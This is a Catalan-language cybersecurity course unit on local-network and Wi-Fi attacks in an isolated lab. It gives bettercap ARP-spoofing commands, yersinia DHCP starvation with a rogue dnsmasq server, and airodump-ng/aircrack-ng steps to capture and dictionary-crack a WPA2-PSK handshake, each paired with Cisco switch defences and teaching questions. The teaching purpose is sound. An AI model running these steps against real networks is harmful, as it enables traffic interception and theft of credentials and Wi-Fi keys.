# A4 · Atacs a la xarxa local i sense fils

> **RA2.** Analitza la seguretat aplicant les tècniques d'una possible amenaça.

!!! abstract "A4 · Atacs a la xarxa local i sense fils (13 h, setmanes 13–17)"
    - **Pt4.1** Port SPAN al 2960 i captura del trànsit d'un segment.
    - **Pt4.2** ARP spoofing i MITM; DHCP starvation i servidor DHCP fals.
    - **Pt4.3** Verificació porpra amb les defenses de C037 activades.
    - **Pt4.4** Auditoria Wi-Fi de xarxes de prova (WEP i WPA2-PSK) i comparació amb WPA3.
    - **D4** Documentació en Markdown al repositori Git.

!!! danger "Topologia física aïllada"
    Aquests atacs afecten tots els equips del segment. Es fan **només a la VLAN 701 o a la topologia
    física aïllada** que indica l'enunciat, mai a la xarxa d'aula. Les xarxes Wi-Fi de prova es creen per
    a la pràctica, amb potència mínima i sense clients reals.

## 1. Per què la capa 2 és vulnerable

Ethernet, ARP i DHCP es van dissenyar per a xarxes de confiança: cap d'aquests protocols autentica qui respon.
Qui és dins del segment pot fer-se passar per un altre equip.

| Atac | Tècnica ATT&CK | Què fa | Contramesura (C037) |
| --- | --- | --- | --- |
| ARP spoofing | T1557.002 | Envia respostes ARP falses i es posa al mig | Dynamic ARP Inspection (DAI) |
| DHCP starvation | T1499 | Esgota el grup d'adreces amb MAC falses | Seguretat de port, límit de taxa |
| Servidor DHCP fals | T1557.003 | Dona una passarel·la o DNS maliciós | DHCP snooping |
| Inundació MAC | — | Omple la taula CAM i el switch inunda el trànsit | Seguretat de port |
| VLAN hopping | — | Negocia un troncal (DTP) o fa doble etiquetatge | `switchport nonegotiate`, VLAN nativa no usada |
| STP | — | Es proclama pont arrel | BPDU Guard, Root Guard |

## 2. Capturar trànsit: SPAN

En un commutador, cada port només veu el seu trànsit. Un port **SPAN** (*mirror*) en rep una còpia:

```text
sw(config)# monitor session 1 source interface fa0/1 - 10 both
sw(config)# monitor session 1 destination interface fa0/24
sw# show monitor session 1
```

Connecta Kali al port destí i captura amb Wireshark (`tcpdump -i eth0 -w span.pcap`).

## 3. ARP spoofing i MITM

```bash
sudo bettercap -iface eth0
» net.probe on
» set arp.spoof.targets 10.70.1.20
» arp.spoof on
» net.sniff on
```

Comprova a la víctima: `ip neigh` mostra la MAC de Kali per a la IP de la passarel·la. Captura un inici de
sessió en un servei en clar (HTTP o Telnet) del laboratori. En acabar, `arp.spoof off` restaura les taules.

## 4. DHCP starvation i servidor fals

```bash
sudo yersinia -G           # mode gràfic: protocol DHCP, "sending DISCOVER packet"
```

Mentre el grup del servidor legítim s'esgota, un servidor fals (per exemple `dnsmasq` a Kali) dona una
passarel·la o un DNS controlats per l'atacant. Comprova a `show ip dhcp binding` del router com s'omple el grup.

## 5. Verificació porpra

Amb el grup de C037, activa les defenses i repeteix cada atac:

```text
sw(config)# ip dhcp snooping
sw(config)# ip dhcp snooping vlan 701
sw(config)# ip arp inspection vlan 701
sw(config-if)# switchport port-security maximum 2
sw# show ip dhcp snooping binding
sw# show ip arp inspection statistics
```

Documenta per a cada atac: si s'atura, quin missatge apareix al registre (syslog/Zabbix) i quina evidència queda.

## 6. Seguretat Wi-Fi

| Protocol | Xifratge | Estat |
| --- | --- | --- |
| WEP | RC4 amb IV de 24 bits | Trencat: la clau es recupera amb prou trànsit |
| WPA2-PSK | AES-CCMP | Segur si la clau és llarga; vulnerable a diccionari si és feble |
| WPA2-Enterprise | 802.1X + RADIUS | Credencials per usuari (C037) |
| WPA3-SAE | AES + SAE (Dragonfly) | Resisteix l'atac de diccionari fora de línia; *forward secrecy* |

```bash
sudo airmon-ng start wlan0                         # mode monitor (targeta USB compatible)
sudo airodump-ng wlan0mon                          # localitza la xarxa de prova (BSSID i canal)
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w prova wlan0mon
aircrack-ng -w diccionari.txt prova-01.cap         # atac de diccionari sobre l'encaixada WPA2
```

L'encaixada de quatre passos de WPA2-PSK permet provar contrasenyes **fora de línia**: per això una clau curta o
de diccionari cau en minuts. WPA3-SAE no ofereix aquesta possibilitat.

## Autoavaluació

??? question "Per què un atacant necessita ser al mateix segment per fer ARP spoofing?"
    Perquè ARP funciona per difusió dins del domini de capa 2; no travessa encaminadors.

??? question "Quina defensa atura un servidor DHCP fals i com funciona?"
    DHCP snooping: només els ports marcats com a de confiança poden enviar respostes DHCP (OFFER/ACK).

??? question "Per què WPA3-SAE resisteix millor les contrasenyes febles que WPA2-PSK?"
    Perquè SAE no deixa capturar res que permeti provar contrasenyes fora de línia: cada intent ha d'interactuar amb la xarxa, cosa que es pot limitar i detectar.

## Criteris d'avaluació treballats

| Criteri | Apartat |
| --- | --- |
| 2c* Comprova els protocols de seguretat (WEP, WPA2-PSK i configuracions de xarxa). | 1, 6 |
| 2f* Explota les vulnerabilitats, només a l'entorn aïllat i dins de l'abast. | 3, 4, 6 |